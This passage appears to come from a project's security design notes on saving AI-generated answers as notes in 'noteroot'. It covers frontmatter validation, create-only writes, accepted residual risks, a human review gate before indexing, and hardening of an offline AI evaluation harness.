- **Frontmatter is built by code, not text.** Fixed keys only (`source`, `model`, `generated_at`, `run_id`, `prompt_hash`, `question`, `retrieved_from`, `confidence`, `tags`), every string double-quoted by the YAML encoder, the question flattened to one line (at most 500 bytes) and the model name checked as one line. noteroot validates the result again on the `ai/` write (#239). The note is tagged `ai-unreviewed`, so it is not indexed.
- **Revalidation before save.** Every note the answer drew on is read again; a locked or removed one purges the run and refuses the save, a changed one is dropped from `retrieved_from` and from the notes the confidence counts, so the grade can only fall.
- **Create-only.** `PUT` with `If-None-Match: *` never overwrites. A `412` is read back: the same `run_id` is success, anything else is `path_exists`.
- **Logs** carry the run id, notebook, confidence and the error cause, never the path, the question or the answer.
- **Failure fallback.** When the preview or the write fails, the panel offers only a download of the answer text, and only for `write_failed`, `write_refused`, `save_unavailable` and network errors (an allow-list in `web/lib/ai-panel.js`). It is never offered for a locked or encrypted notebook (`423`, `encryption_locked`, `409 encrypted`, `ai_encrypted_unsupported`) or for `unknown_run`, `nothing_to_save` and `bad_request`, so locked text is not handed out through the fallback.

Residual risks (accepted; the ADR 0016 owner decision above stays open):

- **SEC-1.2: the question is tied to the run only by its length.** The run stores the question length, not its text, so the text the panel sends can differ from the one asked. It reaches only the `question` field and `prompt_hash` of a note the user previews and saves; it cannot change the answer or the sources.
- **SEC-1.3: saves are not capped per run, and the per-run lock ignores the request context.** Repeated saves with different paths create several notes (each create-only, in `ai/`), and a save waiting on the lock of its run is not released when its own request is cancelled; the 30 s save timeout bounds the write, not the wait.
- **SEC-1.4: a small window between revalidation and the `PUT`.** A note locked in that window can still be quoted in the saved `ai/` note. The result is one note the user previewed; the lock does not cover the copy, and the text stays in history and trash like any `ai/` write.
- **Review rewrite (#244).** **Mark reviewed** is a browser-side edit of one note's frontmatter: it removes the `ai-unreviewed` tag and the `source: ai` line and sets `reviewed:`, and touches nothing else (tests compare the rest of the note byte for byte). The save carries `baseSha` as `If-Match`, so a note edited since it was listed gets `412` and is left alone, and it is never queued offline or sent while the note has unsynced local changes on the device. The path is checked with `safeNotePath` first. This is the step that lets a note into the index, so it stays a person's click; the sidecar never performs it.
- **Review rewrite leaves a `source: ai` line with an indented continuation line as is.** The rewrite removes only a single-line `source: ai`; when the next line is an indented continuation, it does not touch the line, so the marker stays and the note stays unindexed. Fails closed.
- **Accepted (Low): a trailing comment on an inline tags list is dropped.** For `tags: [a, ai-unreviewed] # note` the rewrite writes `tags: [a]` and the comment is lost. Only a comment is lost; no tag or value changes.
- **Accepted (Low): `safeNotePath` rejects names containing two dots.** A note such as `ai/a..b.md` cannot be opened or marked reviewed from the queue (the same rule that blocks `..` segments); it stays unreviewed and so stays out of the index until renamed. Fails closed.
- **Accepted (Low): `GET /n/{slug}/ai/usage` has no rate limit (with the runs endpoints this is SEC-1.3, which stays accepted).** It requires the session, answers two sums from the local ledger and carries no note text, so repeated calls cost little; the limits on `chat` and `index/reconcile` stay as they are.
- **Preview failure.** Saving a failed preview offers a download of the answer text only; no note is created.

### AI evaluation harness (#242)

`cmd/noteroot-ai-eval` reads a gold set of the maintainer's private questions and may write a faithfulness review sheet that contains answer text drawn from notes. Both stay outside the repository: `.gitignore` covers `gold-set*.json(l)` and `eval-baseline*.json`, the command warns when the gold set is inside a git work tree and refuses a review sheet path inside one, and the sheet and baseline are written 0600. The baseline holds four numbers and a free-text note, no question or answer text. The command sends the questions only to the sidecar the operator names, with the shared secret taken from an environment variable (never a flag, never logged or printed); gold-set paths are validated as clean relative note paths and are only compared, never opened. Delete the review sheet after the review. A sidecar error body is never echoed, only its status or error code. The HTTP client never follows redirects, so the secret header reaches only the `-url` host; plain http to a non-loopback host is refused unless `-allow-insecure`; the sidecar's run id is checked against `[A-Za-z0-9_-]{1,64}` before it enters a URL. The review sheet strips control characters (terminal escapes, bidi) from question, paths and answer text, fences the answer in a code block longer than any backtick run in it and writes the checkboxes itself, so prompt-injected note content can neither drive a terminal nor forge a verdict. The sheet and baseline are replaced through a fresh 0600 file and never written through a symlink. Failed questions fail the gate (more than 20 percent, or all of them), and `-write-baseline` writes only after a PASS, so an outage or a regressed run cannot lower the baseline; a baseline from another gold set is refused.
